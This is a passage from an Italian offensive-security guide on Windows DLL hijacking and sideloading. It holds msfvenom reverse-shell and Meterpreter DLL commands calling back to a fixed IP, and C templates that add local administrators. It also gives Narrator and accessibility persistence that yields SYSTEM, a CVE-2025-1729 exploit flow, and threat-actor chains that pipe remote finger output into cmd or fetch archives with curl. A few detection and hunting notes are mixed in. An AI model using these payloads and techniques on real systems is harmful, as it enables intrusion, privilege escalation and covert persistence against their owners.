- **`<bypassTrustedAppStrongNames enabled="true"/>`** può consentire a un’app con attendibilità completa di caricare assembly non firmati o manomessi senza errori di convalida del nome sicuro.<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`** evita i reindirizzamenti dei criteri del publisher verso assembly più recenti.<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** rende più deterministica la selezione del runtime.<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** è particolarmente interessante perché la **CLR disabilita la propria visibilità ETW** dalla configurazione, invece di far sì che l’impianto applichi una patch a `EtwEventWrite` in memoria.

Schema operativo osservato nelle campagne recenti:
- Fase 1: rilascia `setup.exe`, `setup.exe.config` e assembly locali.
- Fase 2: li copia in una cartella di **aggiornamento in AppData** dall’aspetto credibile, rinomina l’host con un nome come `update.exe` e lo riavvia tramite un’**attività pianificata**.
- Fase 3: verifica il contesto di esecuzione (ad esempio il processo padre atteso `svchost.exe` avviato dall’Utilità di pianificazione) prima di caricare la DLL/export finale del RAT.

Spunti per la ricerca:
- **Eseguibili .NET** firmati o comunque legittimi, eseguiti con file **`.config`** adiacenti sospetti in posizioni scrivibili dall’utente.
- File `.config` contenenti **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`** oppure **`etwEnable enabled="false"`**.
- Attività pianificate che riavviano binari di aggiornamento rinominati da **`%LOCALAPPDATA%`** o da directory specifiche dell’applicazione, come `\bin\update\`.
- Catene processo padre/figlio in cui un’attività pianificata avvia un host .NET attendibile che carica immediatamente assembly non forniti dal produttore dalla propria directory.

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Eccezioni sull’ordine di ricerca delle DLL nella documentazione di Windows

Le eccezioni all’ordine di ricerca DLL standard sono indicate nella documentazione di Windows:

- Quando viene rilevata una **DLL con lo stesso nome di una già caricata in memoria** , il sistema ignora la ricerca consueta. Verifica invece la presenza di una redirezione e di un manifesto, prima di usare la DLL già presente in memoria. **In questo caso, il sistema non cerca la DLL**.
- Se la DLL è riconosciuta come **DLL nota** per la versione di Windows in uso, il sistema utilizza la propria versione della DLL nota, insieme a tutte le DLL da cui dipende, **senza eseguire la ricerca**. La chiave del Registro di sistema **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** contiene un elenco di queste DLL note.
- Se una **DLL ha delle dipendenze**, la ricerca delle DLL da cui dipende viene eseguita come se fossero indicate solo tramite i rispettivi **nomi dei moduli**, indipendentemente dal fatto che la DLL iniziale sia stata identificata tramite un percorso completo.

### <span class="translation-source-anchor" id="escalating-privileges"></span>Escalation dei privilegi

**Requisiti**:

- Individuare un processo che opera o opererà con **privilegi diversi** (movimento orizzontale o laterale) e a cui **manca una DLL**.
- Verificare di disporre dell’**accesso in scrittura** a una qualsiasi **directory** in cui verrà **cercata** la **DLL**. Potrebbe trattarsi della directory dell’eseguibile o di una directory inclusa nel percorso di sistema.

Questi prerequisiti sono insoliti nelle configurazioni predefinite: gli eseguibili con privilegi elevati di norma non hanno dipendenze DLL mancanti e gli utenti standard in genere non possono scrivere nelle directory del percorso di ricerca di sistema. Tuttavia, gli ambienti configurati in modo errato possono presentare entrambe le condizioni.\
Se i requisiti sono soddisfatti, consulta il progetto [UACME](https://github.com/hfiref0x/UACME). Sebbene il suo obiettivo principale sia aggirare l’UAC, contiene PoC di DLL hijacking per specifiche versioni di Windows, spesso adattabili alla directory scrivibile individuata.

Nota che puoi **verificare le autorizzazioni di una cartella** eseguendo:<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

E **verificare le autorizzazioni di tutte le cartelle incluse in PATH**:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Puoi anche controllare le importazioni di un eseguibile e le esportazioni di una DLL con:

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

Per una guida completa su come **sfruttare il DLL hijacking per aumentare i privilegi** disponendo delle autorizzazioni di scrittura in una **cartella del percorso di sistema** , consulta:


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>Strumenti automatizzati

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)verifica se disponi delle autorizzazioni di scrittura su una qualsiasi cartella inclusa nel PATH di sistema.\
Altri interessanti strumenti automatizzati per individuare questa vulnerabilità sono le **funzioni di PowerSploit**: _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ e _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>Esempio

Se individui uno scenario sfruttabile, uno degli aspetti più importanti per riuscire a sfruttarlo è **creare una DLL che esporti almeno tutte le funzioni che l’eseguibile importerà da essa**. In ogni caso, il DLL hijacking può essere utile per [passare dal livello di integrità Medio a Elevato **(aggirando l’UAC)**](../../authentication-credentials-uac-and-efs/index.html#uac) o da[ **Elevato a SYSTEM**](../index.html#from-high-integrity-to-system). Puoi trovare un esempio di **come creare una DLL valida** in questo studio sul DLL hijacking incentrato sull’esecuzione tramite DLL hijacking: [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows).\
Inoltre, nella **sezione successiva** puoi trovare alcuni **codici DLL di base** che potrebbero essere utili come **modelli** o per creare una **DLL con funzioni non necessarie esportate**.

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**Creazione e compilazione di DLL**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**Proxy di DLL**

In sostanza, un **proxy DLL** è una DLL in grado di **eseguire il tuo codice dannoso al caricamento** , ma anche di **esporre** e **funzionare** come **previsto** **inoltrando tutte le chiamate alla libreria reale**.

Con lo strumento [**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) o [**Spartacus**](https://github.com/Accenture/Spartacus) puoi **indicare un eseguibile e selezionare la libreria** che vuoi rendere proxy e **generare una DLL proxy** , oppure **indicare la DLL** e **generare una DLL proxy**.

### **Meterpreter**

**Ottenere una shell inversa (x64):**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Ottenere un Meterpreter (x86):**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Creare un utente (x86, non ho trovato una versione x64):**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>Personalizzato

In molti casi, la DLL compilata deve **esportare tutte le funzioni importate dal processo vittima**. Se manca un'esportazione richiesta, il binario non può risolverla e l'exploit fallisce.

<details>
<summary>Modello di DLL C (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>Esempio di DLL C++ con creazione di un utente</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>DLL C alternativa con entry point del thread</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>DLL NativeAOT con inizializzazione attivata dall'esportazione

Una **libreria condivisa .NET NativeAOT autonoma** può essere usata come DLL nativa impiantata senza implementare un `DllMain` esplicito. Esporta metodi C# statici con `[UnmanagedCallersOnly(EntryPoint = "...")]`; quando l'host nativo chiama uno di questi entry point generati dal compilatore, NativeAOT inizializza il modulo e un metodo `[ModuleInitializer]` viene eseguito prima del corpo C# esportato. L'output non richiede un runtime .NET installato separatamente.<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

La DLL deve comunque avere i **nomi di esportazione e le firme compatibili con l'ABI** effettivamente invocati dall'host selezionato. Gli stub minimi possono bastare per attivare l'inizializzazione, ma le esportazioni mancanti possono impedire il caricamento e una firma errata può corrompere la chiamata. Enumera le importazioni dell'host e convalida il risultato con `dumpbin /exports payload.dll` prima di rinominare l'output con il nome della dipendenza previsto dall'host.<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>DLL esportata NativeAOT minimale</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

Configura il progetto come libreria condivisa nativa di Windows autonoma:<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

Posiziona la DLL rinominata accanto all'eseguibile vulnerabile copiato e avvia l'host tramite il percorso di codice che chiama l'esportazione compatibile. Questo approccio basato su un inizializzatore evita di inserire operazioni complesse direttamente in `DllMain`, ma i prerequisiti del sideload restano invariati: il loader deve risolvere la dipendenza in base al nome, selezionare la directory dell'applicazione, e non soddisfarla prima tramite KnownDLLs, un modulo già caricato, reindirizzamento SxS o flag `LOAD_LIBRARY_SEARCH_*` con restrizioni.<sup>[[26]](#references)[[30]](#references)</sup>

Per i modelli nativi convenzionali, consulta [Payload Windows in C](../windows-c-payloads.md). Una prima fase caricata tramite sideload può successivamente eseguire l'[hollowing di processo](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe), ma si tratta di una tecnica di iniezione distinta, non parte della risoluzione della DLL.

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>Rilevamento: caricamenti di librerie con DLL camuffate

Elastic Defend 9.5.0 arricchisce un evento di caricamento di una libreria con `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"` quando il file caricato non è firmato da Microsoft e il suo nome file coincide con quello presente nell'inventario memorizzato nella cache da Elastic dei nomi delle DLL di Windows/sistema. Questo sposta l'inventario dei nomi file e l'analisi della posizione di sistema e della firma nel sensore endpoint; l'EQL di base può quindi essere ridotto a:<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

Considera l'arricchimento un indicatore di alto valore su cui indagare, non una prova di per sé. La fiducia aumenta quando un host firmato carica la DLL dalla propria directory **scrivibile dall'utente** , la DLL è non firmata/non attendibile e `dll.Ext.relative_file_creation_time` indica che è stata creata poco prima del caricamento. Limita le esclusioni alla combinazione esatta di autore + processo host + percorso di installazione; non sopprimere globalmente un nome DLL coincidente, perché gli installatori e le applicazioni legittimi possono includere librerie private con nomi simili a quelli di sistema.<sup>[[26]](#references)</sup>

Nei sensori privi di questo arricchimento, approssima il comportamento correlando un nome DLL coincidente con un percorso di caricamento non di sistema, una firma Microsoft assente/non attendibile e un breve intervallo tra la creazione del file e il caricamento. È necessario mantenere un inventario dei nomi DLL ed escludere in modo mirato `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS` e gli altri percorsi di distribuzione approvati.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>Caso di studio: dirottamento della DLL di localizzazione Narrator OneCore TTS (accessibilità/tecnologie assistive)

All'avvio, Windows Narrator.exe continua a cercare una DLL di localizzazione prevedibile e specifica per la lingua, che può essere dirottata per eseguire codice arbitrario e garantire persistenza.<sup>[[7]](#references)</sup>

Informazioni principali
- Percorso di ricerca (build attuali): `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US).
- Percorso precedente (build meno recenti): `%windir%\System32\speech\engine\tts\msttslocenus.dll`.
- Se nel percorso OneCore è presente una DLL scrivibile controllata dall'attaccante, questa viene caricata ed esegue `DllMain(DLL_PROCESS_ATTACH)`. Non sono necessarie esportazioni.

Individuazione con Procmon
- Filtro: `Process Name is Narrator.exe` e `Operation is Load Image` oppure `CreateFile`.
- Avvia Narrator e osserva il tentativo di caricamento del percorso indicato sopra.

DLL minima
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

Silenzio OPSEC
- Un dirottamento ingenuo parlerà/mostrerà evidenziazioni nell'interfaccia utente. Per operare senza farsi notare, all'aggancio enumera i thread di Narrator, apri il thread principale (`OpenThread(THREAD_SUSPEND_RESUME)`) e sospendilo con `SuspendThread`; prosegui nel tuo thread. Consulta il PoC per il codice completo.<sup>[[8]](#references)</sup>

Attivazione e persistenza tramite la configurazione di Accessibilità
- Contesto utente (HKCU): `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SYSTEM (HKLM): `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Con quanto sopra, avviando Narrator viene caricato il DLL inserito. Sul desktop sicuro (schermata di accesso), premi CTRL+WIN+ENTER per avviare Narrator; il tuo DLL viene eseguito come SYSTEM sul desktop sicuro.

Esecuzione SYSTEM attivata da RDP (movimento laterale)
- Consenti il livello di sicurezza RDP classico: `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- Connettiti all'host tramite RDP; nella schermata di accesso premi CTRL+WIN+ENTER per avviare Narrator; il tuo DLL viene eseguito come SYSTEM sul desktop sicuro.
- L'esecuzione si interrompe quando la sessione RDP viene chiusa: esegui tempestivamente l'iniezione/la migrazione.

Porta la tua accessibilità (BYOA)
- Puoi clonare una voce di registro di uno strumento di accessibilità (AT) integrato (ad es. CursorIndicator), modificarla per puntare a un eseguibile/DLL arbitrario, importarla e poi impostare `configuration` sul nome di quell'AT. In questo modo, l'esecuzione arbitraria viene instradata tramite il framework di accessibilità.

Note
- La scrittura in `%windir%\System32` e la modifica dei valori HKLM richiedono i diritti di amministratore.
- Tutta la logica del payload può risiedere in `DLL_PROCESS_ATTACH`; non sono necessari export.

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>Caso di studio: CVE-2025-1729 - Escalation dei privilegi tramite TPQMAssistant.exe

Questo caso illustra il **dirottamento phantom di DLL** nel TrackPoint Quick Menu di Lenovo (`TPQMAssistant.exe`), identificato come **CVE-2025-1729**.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>Dettagli della vulnerabilità

- **Componente**: `TPQMAssistant.exe`, situato in `C:\ProgramData\Lenovo\TPQM\Assistant\`.
- **Attività pianificata**: `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` viene eseguita ogni giorno alle 9:30 sotto il contesto dell'utente connesso.
- **Autorizzazioni della directory**: scrivibile da `CREATOR OWNER`, consentendo agli utenti locali di inserire file arbitrari.
- **Comportamento nella ricerca di DLL**: tenta innanzitutto di caricare `hostfxr.dll` dalla directory di lavoro e registra "NAME NOT FOUND" se il file manca, indicando la precedenza della ricerca nella directory locale.

### <span class="translation-source-anchor" id="exploit-implementation"></span>Implementazione dell'exploit

Un aggressore può inserire uno stub malevolo di `hostfxr.dll` nella stessa directory, sfruttando l'assenza della DLL per ottenere l'esecuzione di codice nel contesto dell'utente:

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>Flusso dell’attacco

1. Come utente standard, inserisci `hostfxr.dll` in `C:\ProgramData\Lenovo\TPQM\Assistant\`.
2. Attendi che l'attività pianificata venga eseguita alle 9:30 nel contesto dell'utente corrente.
3. Se al momento dell'esecuzione dell'attività è connesso un amministratore, la DLL dannosa viene eseguita nella sessione dell'amministratore con integrità media.
4. Combina le tecniche standard di bypass di UAC per passare dall'integrità media ai privilegi SYSTEM.

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>Caso di studio: dropper con CustomAction MSI e DLL side-loading tramite host firmato (wsc_proxy.exe)

Gli autori delle minacce spesso abbinano i dropper basati su MSI al DLL side-loading per eseguire payload all'interno di un processo attendibile e firmato.<sup>[[10]](#references)</sup>

Panoramica della catena
- L'utente scarica un MSI. Durante l'installazione tramite interfaccia grafica, una CustomAction viene eseguita in modo invisibile (ad esempio, LaunchApplication o un'azione VBScript) e ricostruisce lo stadio successivo a partire dalle risorse incorporate.
- Il dropper scrive un EXE legittimo e firmato e una DLL dannosa nella stessa directory (coppia di esempio: wsc_proxy.exe firmato da Avast e wsc.dll controllato dall'autore dell'attacco).
- All'avvio dell'EXE firmato, l'ordine di ricerca delle DLL di Windows carica prima wsc.dll dalla directory di lavoro, eseguendo il codice dell'autore dell'attacco con un processo padre firmato (ATT&CK T1574.001).

Analisi MSI (cosa cercare)
- Tabella CustomAction:
  - Cerca le voci che eseguono file eseguibili o VBScript. Esempio di schema sospetto: LaunchApplication che esegue in background un file incorporato.
  - In Orca (Microsoft Orca.exe), esamina le tabelle CustomAction, InstallExecuteSequence e Binary.
- Payload incorporati o suddivisi nel file CAB dell'MSI:
  - Estrazione amministrativa: msiexec /a package.msi /qb TARGETDIR=C:\out
  - Oppure usa lessmsi: lessmsi x package.msi C:\out
  - Cerca più frammenti di piccole dimensioni, concatenati e decrittati da una CustomAction VBScript. Flusso tipico:

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

Side-loading pratico con wsc_proxy.exe
- Inserisci questi due file nella stessa cartella:
  - wsc_proxy.exe: host legittimo e firmato (Avast). Il processo tenta di caricare per nome wsc.dll dalla propria directory.
  - wsc.dll: DLL dell'autore dell'attacco. Se non sono richieste esportazioni specifiche, può bastare DllMain; altrimenti, crea una DLL proxy e inoltra le esportazioni richieste alla libreria autentica, eseguendo al contempo il payload in DllMain.
- Crea un payload DLL minimale:

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- Per i requisiti di esportazione, usa un framework proxy (ad esempio, DLLirant/Spartacus) per generare una DLL di inoltro che esegua anche il payload.

- Questa tecnica si basa sulla risoluzione dei nomi DLL da parte del binario host. Se l'host usa percorsi assoluti o flag di caricamento sicuro (ad es. LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories), il dirottamento potrebbe non riuscire.
- KnownDLLs, SxS ed esportazioni inoltrate possono influire sulle priorità e vanno considerate durante la selezione del binario host e del set di esportazioni.

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>Triadi firmate + payload crittografati (caso di studio ShadowPad)

Check Point ha descritto come Ink Dragon distribuisca ShadowPad usando una **triade di tre file** per mimetizzarsi tra i software legittimi, mantenendo al contempo il payload principale crittografato su disco:<sup>[[12]](#references)</sup>

1. **File EXE host firmato** – vengono abusati prodotti di fornitori come AMD, Realtek o NVIDIA (`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`). Gli aggressori rinominano l'eseguibile per farlo sembrare un binario Windows (ad esempio `conhost.exe`), ma la firma Authenticode rimane valida.
2. **DLL loader malevola** – depositata accanto all'EXE con un nome previsto (`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`). La DLL è solitamente un binario MFC offuscato con il framework ScatterBrain; il suo unico compito è individuare il blob crittografato, decrittarlo e mappare ShadowPad in modo riflessivo.
3. **Blob del payload crittografato** – spesso archiviato come `<name>.tmp` nella stessa directory. Dopo aver mappato in memoria il payload decrittato, il loader elimina il file TMP per distruggere le prove forensi.

Note sulle tecniche operative:

* Rinominare l'EXE firmato (mantenendo l'originale `OriginalFileName` nell'intestazione PE) gli consente di spacciarsi per un binario Windows conservando la firma del fornitore. Replicate quindi l'abitudine di Ink Dragon di distribuire binari dall'aspetto simile a `conhost.exe` che in realtà sono utilità AMD/NVIDIA.
* Poiché l'eseguibile continua a essere considerato attendibile, per la maggior parte dei controlli di allowlisting è sufficiente che la DLL malevola si trovi accanto a esso. Concentratevi sulla personalizzazione della DLL loader; in genere il processo padre firmato può essere eseguito senza modifiche.
* Il decryptor di ShadowPad si aspetta che il blob TMP si trovi accanto al loader e sia scrivibile, così da poter azzerare il file dopo la mappatura. Mantenete la directory scrivibile finché il payload non viene caricato; una volta in memoria, il file TMP può essere eliminato senza rischi per l'OPSEC.

## <span class="translation-source-anchor" id="payload-embedded-in-a-modified-side-loading-host"></span>Payload incorporato in un host modificato per il sideloading

A differenza di una configurazione di sideloading con un blob crittografato separato, questa variante memorizza shellcode crittografato con XOR **all’interno di un eseguibile host modificato**. Quando l’eseguibile carica tramite sideloading la DLL loader adiacente, la DLL legge e decrittografa lo stage incorporato e lo esegue in memoria. Sono necessari entrambi i file: sostituendo l’eseguibile modificato con una copia non modificata si rimuove lo stage incorporato. Non presumere che l’host mantenga la firma o l’hash originali.<sup>[[37]](#references)</sup>

## <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>Stager LOLBAS + catena di sideloading con archivio preparato (finger → tar/curl → WMI)

Gli operatori associano il sideloading di DLL a LOLBAS, così che l'unico artefatto personalizzato su disco sia la DLL malevola accanto all'EXE attendibile:<sup>[[1]](#references)</sup>

- **Loader di comandi remoti (Finger):** PowerShell nascosto avvia `cmd.exe /c`, recupera comandi da un server Finger e li inoltra a `cmd`:

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host` recupera testo tramite TCP/79; `| cmd` esegue la risposta del server, consentendo agli operatori di cambiare il secondo stadio lato server.

- **Download/estrazione integrati:** scaricare un archivio con un'estensione innocua, estrarlo e predisporre il target del sideloading insieme alla DLL in una cartella `%LocalAppData%` casuale:

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` nasconde l'avanzamento e segue i reindirizzamenti; `tar -xf` usa il tar integrato in Windows.

- **Avvio tramite WMI/CIM:** avviare l'EXE tramite WMI, in modo che la telemetria mostri un processo creato da CIM mentre carica la DLL presente nella stessa directory:

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - Funziona con i binari che preferiscono le DLL locali (ad es. `intelbq.exe`, `nearby_share.exe`); il payload (ad es. Remcos) viene eseguito con il nome attendibile.

- **Ricerca di minacce:** generare un avviso su `forfiles` quando `/p`, `/m` e `/c` compaiono insieme; è una combinazione insolita al di fuori degli script di amministrazione.


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>Caso di studio: dropper NSIS + sideloading di Bitdefender Submission Wizard (Chrysalis)

Una recente intrusione di Lotus Blossom ha abusato di una catena di aggiornamento attendibile per distribuire un dropper compresso con NSIS, che preparava un sideloading di DLL e payload interamente in memoria.<sup>[[13]](#references)</sup>

Flusso delle tecniche operative
- `update.exe` (NSIS) crea `%AppData%\Bluetooth`, la contrassegna come **NASCOSTA**, vi deposita una versione rinominata di Bitdefender Submission Wizard, `BluetoothService.exe`, una DLL malevola `log.dll` e un blob crittografato `BluetoothService`, quindi avvia l'EXE.
- L’eseguibile host importa `log.dll` e chiama `LogInit`/`LogWrite`. `LogInit` carica il blob con mmap; `LogWrite` lo decifra con un flusso personalizzato basato su LCG (costanti **0x19660D** / **0x3C6EF35F**, materiale della chiave derivato da un hash precedente), sovrascrive il buffer con shellcode in chiaro, libera i temporanei e vi salta.
- Per evitare una IAT, il loader risolve le API calcolando l’hash dei nomi delle esportazioni con **base FNV-1a 0x811C9DC5 + primo 0x1000193**, quindi applica un avalanche in stile Murmur (**0x85EBCA6B**) e confronta il risultato con hash target salati.

Shellcode principale (Chrysalis)
- Decifra un modulo principale simile a un PE ripetendo addizione/XOR/sottrazione con la chiave `gQ2JR&9;` in cinque passaggi, quindi carica dinamicamente `Kernel32.dll` → `GetProcAddress` per completare la risoluzione degli import.
- Ricostruisce le stringhe dei nomi delle DLL a runtime tramite trasformazioni di rotazione dei bit/XOR per carattere, quindi carica `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32`.
- Usa un secondo resolver che scorre **PEB → InMemoryOrderModuleList**, analizza ogni tabella delle esportazioni in blocchi di 4 byte con una combinazione in stile Murmur e ricorre a `GetProcAddress` solo se l’hash non viene trovato.

Configurazione incorporata e C2
- La configurazione si trova nel file `BluetoothService` depositato, all’**offset 0x30808** (dimensione **0x980**) ed è decifrata con RC4 usando la chiave `qwhvb^435h&*7`, rivelando l’URL C2 e lo User-Agent.
- I beacon creano un profilo host delimitato da punti, antepongono il tag `4Q`, quindi lo cifrano con RC4 usando la chiave `vAuig34%^325hGV` prima di inviarlo tramite `HttpSendRequestA` su HTTPS. Le risposte vengono decifrate con RC4 e instradate tramite uno switch sui tag (`4T` shell, `4V` esecuzione di processi, `4W/4X` scrittura di file, `4Y` lettura/esfiltrazione, `4\\` disinstallazione, `4` enumerazione di unità/file e casi di trasferimento a blocchi).
- La modalità di esecuzione è determinata dagli argomenti CLI: senza argomenti = installa la persistenza (servizio/chiave Run) con riferimento a `-i`; `-i` riavvia il processo con `-k`; `-k` salta l’installazione ed esegue il payload.

Loader alternativo osservato
- La stessa intrusione ha depositato Tiny C Compiler ed eseguito `svchost.exe -nostdlib -run conf.c` da `C:\ProgramData\USOShared\`, con `libtcc.dll` nella stessa directory. Il codice sorgente C fornito dall’aggressore incorporava shellcode, compilato ed eseguito in memoria senza scrivere un PE su disco. Per riprodurre:

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- Questa fase di compilazione ed esecuzione basata su TCC importava `Wininet.dll` a runtime e prelevava uno shellcode di seconda fase da un URL hardcoded, offrendo un loader flessibile che si maschera da esecuzione di un compilatore.

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>Sideloading di un host firmato con proxy delle esportazioni e sospensione dei thread dell’host

